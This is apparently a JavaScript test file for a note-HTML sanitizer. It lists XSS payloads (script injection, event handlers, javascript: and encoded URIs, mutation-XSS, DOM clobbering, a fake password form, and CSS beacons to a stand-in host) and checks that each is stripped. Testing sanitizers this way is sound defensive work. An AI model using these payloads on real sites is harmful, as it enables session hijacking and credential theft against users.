// Saved note HTML is cleaned with an allowlist before it is shown, saved or pasted.
import test from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync, readdirSync } from 'node:fs'
import { join } from 'node:path'
import { JSDOM } from 'jsdom'
import { createNoteSanitizer, asNoteHtml, safeStyle } from './sanitize.js'

const clean = createNoteSanitizer(new JSDOM('').window)
const parse = (html) => new JSDOM(`<div id="x">${html}</div>`).window.document.getElementById('x')

const MALICIOUS = [
  '<script>alert(1)</script>', '<img src=x onerror="alert(1)">', '<svg onload=alert(1)><circle/></svg>', '<svg><script>alert(1)</script></svg>',
  '<div onclick="steal()">x</div>', '<p onmouseover=steal() onfocus="steal()" tabindex=0>x</p>', '<iframe src="https://evil.test"></iframe>', '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<a href="javascript:alert(1)">x</a>', '<a href="JaVaScRiPt:alert(1)">x</a>', '<a href="  javascript:alert(1)">x</a>', '<a href="java\tscript:alert(1)">x</a>', '<a href="&#106;avascript:alert(1)">x</a>',
  '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>', '<a href="vbscript:msgbox(1)">x</a>',
  '<form action="https://evil.test"><input name="password" type="password"><button formaction="javascript:alert(1)">Sign In</button></form>',
  '<object data="x.swf"></object><embed src="x.swf">', '<meta http-equiv="refresh" content="0;url=https://evil.test">', '<base href="https://evil.test/">', '<link rel="stylesheet" href="https://evil.test/x.css">',
  '<style>body{background:url(https://evil.test/?c)}</style>', '<div style="background-image:url(https://evil.test/track)">x</div>', '<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999">x</div>',
  '<div style="color:red;width:expression(alert(1))">x</div>', '<span style="color:\\75rl(x)">x</span>', '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">', '<form id="f"></form><div id="location" name="cookie">x</div>', '<video><source onerror="alert(1)"></video>', '<template><script>alert(1)</script></template>',
  '<a href="https://ok.test" target="_self" onclick="x()">x</a>', '<xmp><img src=x onerror=alert(1)></xmp>', '<div data-test="1" class="admin" contenteditable="false">x</div>',
]

test('malicious samples keep no script, handler, frame, form or dangerous link', () => {
  for (const sample of MALICIOUS) {
    const out = clean(sample)
    const all = [...parse(out).querySelectorAll('*')]
    for (const el of all) {
      assert.doesNotMatch(el.nodeName.toLowerCase(), /^(script|iframe|form|input|button|object|embed|meta|base|link|style|svg|math|img|video|source|template|textarea|select)$/, `${sample} -> ${out}`)
      for (const { name, value } of el.attributes) {
        assert.doesNotMatch(name, /^(on|data-|id$|class$|name$|src|action|formaction|contenteditable|tabindex)/i, `${sample} -> ${out}`)
        if (name === 'href') assert.doesNotMatch(value.replace(/[\u0000- ]/g, ''), /^(javascript|data|vbscript):/i, `${sample} -> ${out}`)
        if (name === 'style') assert.doesNotMatch(value, /url|expression|position|z-index|\\/i, `${sample} -> ${out}`)
        if (name === 'target') assert.equal(value, '_blank')
      }
    }
    assert.equal(clean(out), out, `cleaning twice changes nothing: ${sample}`)
  }
})
test('what the editor saves is kept as it was', () => {
  for (const html of [
    '<b>Bold</b> <i>italic</i> <u>under</u> <strike>struck</strike>', 'First<div>Second</div><div><br></div><div>After a blank line<br>and a break</div>',
    '<div style="text-align: center">Centered</div>', '<ul><li>One</li><li>Two<ul><li>Nested</li></ul></li></ul><ol start="3"><li>Three</li></ol>',
    '<font color="#dc2626">Red</font> <font style="font-size: 18px">Large</font> <font color="#2563eb" face="Arial" size="5">Blue</font>',
    '<span style="font-weight: bold; color: rgb(220, 38, 38)">Pasted</span>', 'A &amp; B &lt; C', '<h2>Heading</h2><p>Paragraph</p><blockquote>Quote</blockquote><table><tbody><tr><td colspan="2">Cell</td></tr></tbody></table>',
  ]) assert.equal(clean(html), html)
})
test('ordinary links stay, and open safely in their own tab', () => {
  for (const href of ['https://venue.test/plan?a=1', 'http://venue.test', 'mailto:dock@venue.test', 'tel:+15550199', '/venues/v1', 'venue-plan.pdf', '#dock']) {
    const a = parse(clean(`<a href="${href}">Plan</a>`)).querySelector('a')
    assert.deepEqual([a.getAttribute('href'), a.getAttribute('target'), a.getAttribute('rel'), a.textContent], [href, '_blank', 'noopener noreferrer', 'Plan'])
  }
  assert.equal(clean('<a href="javascript:alert(1)">Plan</a>'), '<a>Plan</a>')
})
test('removed wrappers keep their words', () => {
  assert.equal(clean('<form>Call the <button>dock</button></form><center>now</center>'), 'Call the docknow')
  assert.equal(clean('<script>alert(1)</script>Safe'), 'Safe')
})
test('style keeps only text formatting', () => {
  assert.equal(safeStyle('color: #333; position: fixed; TEXT-ALIGN: right; background: url(x); font-size: 18px'), 'color: #333; text-align: right; font-size: 18px')
  assert.equal(safeStyle('color: var(--x); width: 1px; behavior: url(#x)'), '')
})
test('older plain text notes keep their line breaks and angle brackets', () => {
  assert.equal(clean(asNoteHtml('Load in <TBD>\nDoors at 6 < 7\r\nA &amp; B')), 'Load in &lt;TBD&gt;<br>Doors at 6 &lt; 7<br>A &amp; B')
  assert.equal(asNoteHtml('<div>Already\nHTML</div>'), '<div>Already\nHTML</div>')
  assert.equal(clean(asNoteHtml(null)), '')
})
test('the Notes tab cleans what it shows, saves and pastes', () => {
  const tab = readFileSync(new URL('../../components/NotesTab.js', import.meta.url), 'utf8')
  assert.match(tab, /editorRef\.current\.innerHTML = sanitizeNote\(asNoteHtml\(note\.content\)\)/)
  assert.match(tab, /edited\(note\.eventId, \(\) => sanitizeNote\(editor\.innerHTML\)\)/)
  assert.match(tab, /execCommand\('insertHTML', false, sanitizeNote\(html\)\)/)
})
test('no other screen puts saved text into the page as HTML', () => {
  const root = new URL('../../', import.meta.url).pathname
  const walk = (d) => readdirSync(join(root, d), { withFileTypes: true }).flatMap(e => (e.isDirectory() ? walk(join(d, e.name)) : [join(d, e.name)]))
  const found = ['app', 'components', 'lib'].flatMap(walk).filter(f => f.endsWith('.js') && !f.endsWith('.test.js'))
    .flatMap(f => (readFileSync(join(root, f), 'utf8').match(/dangerouslySetInnerHTML|\.innerHTML\s*=|insertAdjacentHTML|\.outerHTML\s*=|setHTML\(|document\.write|srcDoc/g) || []).map(m => `${f}: ${m.replace(/\s+/g, ' ')}`))
  // the layout's own theme script is fixed text written here
  assert.deepEqual(found, [`${join('app', 'layout.js')}: dangerouslySetInnerHTML`, `${join('components', 'NotesTab.js')}: .innerHTML =`])
})
